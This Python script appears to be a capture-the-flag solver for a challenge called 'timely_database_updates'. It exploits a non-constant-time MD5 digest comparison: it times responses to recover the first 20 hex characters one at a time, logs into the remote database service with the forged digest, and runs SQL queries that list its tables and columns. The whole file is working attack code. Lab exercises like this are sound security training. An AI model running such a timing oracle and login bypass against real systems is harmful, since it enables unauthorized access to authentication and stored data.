#!/usr/bin/env python3
"""Timing side-channel solver for the 'timely_database_updates' challenge.

The server (CVE-2026-6478, non-constant-time comparison) compares the submitted
MD5 digest character by character and only checks the first 20 hex chars. Each
correct leading character costs ~40 ms extra, so we recover the secret prefix
one position at a time by picking the hex char with the largest response time.
"""

import socket
import time

HOST, PORT = "cns-test.idlab.uantwerpen.be", 50012
HEX = "0123456789abcdef"
PREFIX_LEN = 20          # only the first 20 chars are checked
SAMPLES = 2              # signal is ~40ms/char vs ~1ms jitter; 2 is plenty


def recv_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def attempt(digest32, want=b"ctfdb=> "):
    """Send a 32-hex line, return (elapsed_ms, raw_response_bytes)."""
    sock = socket.create_connection((HOST, PORT), timeout=10)
    try:
        recv_until(sock, b"required")
        t0 = time.time()
        sock.sendall((digest32 + "\n").encode())
        # read until success prompt OR failure; stop on either
        data = b""
        while want not in data and b"failed" not in data and b"bye" not in data.lower():
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
        return (time.time() - t0) * 1000, data
    finally:
        sock.close()


def recover_prefix():
    known = ""
    for pos in range(PREFIX_LEN):
        best_c, best_t = None, -1.0
        for c in HEX:
            cand = (known + c).ljust(32, "0")
            t = max(attempt(cand)[0] for _ in range(SAMPLES))
            if t > best_t:
                best_t, best_c = t, c
        known += best_c
        print(f"[+] pos {pos:2d}: {best_c}  ({best_t:6.1f} ms)  prefix={known}")
    return known


def run_session(digest32, commands):
    """Log in with a known-good digest and run SQL commands."""
    sock = socket.create_connection((HOST, PORT), timeout=15)
    try:
        print(recv_until(sock, b"required").decode(errors="replace"))
        sock.sendall((digest32 + "\n").encode())
        print(recv_until(sock, b"ctfdb=> ").decode(errors="replace"), end="")
        for cmd in commands:
            print(cmd)
            sock.sendall((cmd + "\n").encode())
            print(recv_until(sock, b"ctfdb=> ").decode(errors="replace"), end="")
    finally:
        sock.close()


def main():
    print("[*] Recovering first-20 digest via timing oracle...")
    prefix = recover_prefix()
    digest = prefix.ljust(32, "0")
    print(f"\n[+] Recovered prefix : {prefix}")
    print(f"[+] Login digest     : {digest}\n")

    discovery = [
        "SELECT table_name FROM information_schema.tables WHERE table_schema='public';",
        "SELECT column_name, table_name FROM information_schema.columns WHERE table_schema='public';",
    ]
    run_session(digest, discovery)


if __name__ == "__main__":
    main()
